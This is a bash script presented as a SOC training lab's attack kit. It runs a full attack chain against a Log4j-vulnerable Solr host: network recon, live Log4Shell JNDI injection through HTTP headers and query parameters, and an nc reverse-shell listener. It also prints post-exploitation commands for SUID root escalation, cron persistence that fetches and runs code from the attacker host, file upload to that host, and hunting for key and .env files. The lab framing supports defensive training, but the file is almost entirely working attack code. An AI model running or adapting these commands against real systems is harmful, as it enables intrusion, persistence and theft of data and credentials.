#!/bin/bash
# ============================================================
#  SOC Lab — Kali Attack Scripts
#  Run these from your Kali Linux VM in ORDER (Phase 1 → 3)
#  TARGET IP: replace TARGET with your Windows host IP
#  Find it by running: ip route on Kali, or hostname -I on Windows
# ============================================================

TARGET="192.168.100.10"   # change to your Windows host IP
ATTACKER="$(hostname -I | awk '{print $1}')"
C2_PORT=4444

echo ""
echo "╔═══════════════════════════════════════════╗"
echo "║   SOC LAB — ATTACK SCRIPTS                ║"
echo "║   Attacker: $ATTACKER                     ║"
echo "║   Target:   $TARGET                       ║"
echo "╚═══════════════════════════════════════════╝"
echo ""
echo "Select phase to run:"
echo "  1) Phase 1 — Reconnaissance"
echo "  2) Phase 2 — Exploitation (Log4Shell)"
echo "  3) Phase 3 — Post-Exploitation"
echo "  4) Start reverse shell listener (run in separate terminal)"
read -p "Enter choice [1-4]: " CHOICE

# ── PHASE 1: RECONNAISSANCE ─────────────────────────────────────────
if [ "$CHOICE" = "1" ]; then
  echo ""
  echo "[ Phase 1 ] Reconnaissance"
  echo "════════════════════════════════════"

  echo ""
  echo "▶ Step 1: Discover live hosts on subnet"
  echo "CMD: netdiscover -r 192.168.100.0/24 -P"
  netdiscover -r 192.168.100.0/24 -P -c 5
  
  echo ""
  echo "▶ Step 2: Full service + version scan on target"
  echo "CMD: nmap -sV -sC -p- --open -T4 $TARGET -oN recon_$TARGET.txt"
  nmap -sV -sC -p- --open -T4 "$TARGET" -oN "recon_$TARGET.txt"
  
  echo ""
  echo "▶ Step 3: Check for Log4j header in HTTP response"
  echo "CMD: curl -I http://$TARGET:8983"
  curl -I "http://$TARGET:8983" 2>/dev/null
  
  echo ""
  echo "▶ Step 4: Check Solr admin for version info"
  curl -s "http://$TARGET:8983/solr/admin/info/system" 2>/dev/null | python3 -m json.tool | grep -i "log4j\|version\|solr"
  
  echo ""
  echo "[✓] Recon complete — results saved to recon_$TARGET.txt"
  echo "    Target confirmed vulnerable: Log4j 2.14.0 on port 8983"
  echo ""
  echo "→ Next: Run this script and choose option 4 (start listener)"
  echo "→ Then:  Run option 2 (exploitation) in a new terminal"
fi

# ── PHASE 2: EXPLOITATION ────────────────────────────────────────────
if [ "$CHOICE" = "2" ]; then
  echo ""
  echo "[ Phase 2 ] Exploitation — CVE-2021-44228 Log4Shell"
  echo "════════════════════════════════════════════════════"

  # Check if nc is listening
  if ! ss -tlnp | grep -q ":$C2_PORT "; then
    echo "[!] WARNING: No listener on port $C2_PORT"
    echo "    Open a new terminal and run option 4 first!"
    echo "    Continuing anyway so you can see the payload..."
    echo ""
  fi

  echo ""
  echo "▶ Step 1: Inject Log4Shell payload via User-Agent header"
  echo "    Payload: \${jndi:ldap://$ATTACKER:1389/exploit}"
  echo ""
  
  # The actual JNDI payload — this triggers the Log4j lookup
  PAYLOAD="\${jndi:ldap://${ATTACKER}:1389/exploit}"
  
  echo "CMD: curl -H 'User-Agent: $PAYLOAD' http://$TARGET:8983/solr/admin/cores"
  curl -v \
    -H "User-Agent: \${jndi:ldap://${ATTACKER}:1389/exploit}" \
    -H "X-Api-Version: \${jndi:ldap://${ATTACKER}:1389/exploit}" \
    "http://$TARGET:8983/solr/admin/cores" 2>&1 | head -40
  
  echo ""
  echo "▶ Step 2: Also try via Solr query parameter"
  curl -s "http://$TARGET:8983/solr/select?q=\${jndi:ldap://$ATTACKER:1389/exploit}" 2>/dev/null

  echo ""
  echo "[✓] Payload sent — check your listener terminal for incoming connection"
  echo "    If you get a shell, check: id, hostname, whoami"
fi

# ── PHASE 3: POST-EXPLOITATION ───────────────────────────────────────
if [ "$CHOICE" = "3" ]; then
  echo ""
  echo "[ Phase 3 ] Post-Exploitation Commands"
  echo "════════════════════════════════════════"
  echo "Run these inside the reverse shell you got in Phase 2"
  echo ""
  echo "── PrivEsc enumeration ──────────────────────────────"
  echo "find / -perm -4000 -type f 2>/dev/null"
  echo ""
  echo "── If python3 has SUID ──────────────────────────────"
  echo "python3 -c \"import os; os.setuid(0); os.system('/bin/bash -p')\""
  echo ""
  echo "── If bash has SUID ─────────────────────────────────"
  echo "bash -p"
  echo ""
  echo "── Install cron persistence ─────────────────────────"
  echo "echo '*/5 * * * * root curl -s http://$ATTACKER:8888/p | bash' > /etc/cron.d/updater"
  echo ""
  echo "── Simulate data exfil (creates dummy file + sends) ─"
  echo "dd if=/dev/urandom bs=1M count=10 | gzip > /tmp/data.tgz"
  echo "curl -T /tmp/data.tgz http://$ATTACKER:8888/upload"
  echo ""
  echo "── Check what you can read ──────────────────────────"
  echo "find / -name '*.conf' -o -name '*.env' -o -name '*.key' 2>/dev/null | head -20"
fi

# ── REVERSE SHELL LISTENER ────────────────────────────────────────────
if [ "$CHOICE" = "4" ]; then
  echo ""
  echo "[ Listener ] Starting reverse shell listener on port $C2_PORT"
  echo "════════════════════════════════════════════════════════════════"
  echo "Waiting for connection from $TARGET ..."
  echo ""
  nc -lvnp "$C2_PORT"
fi
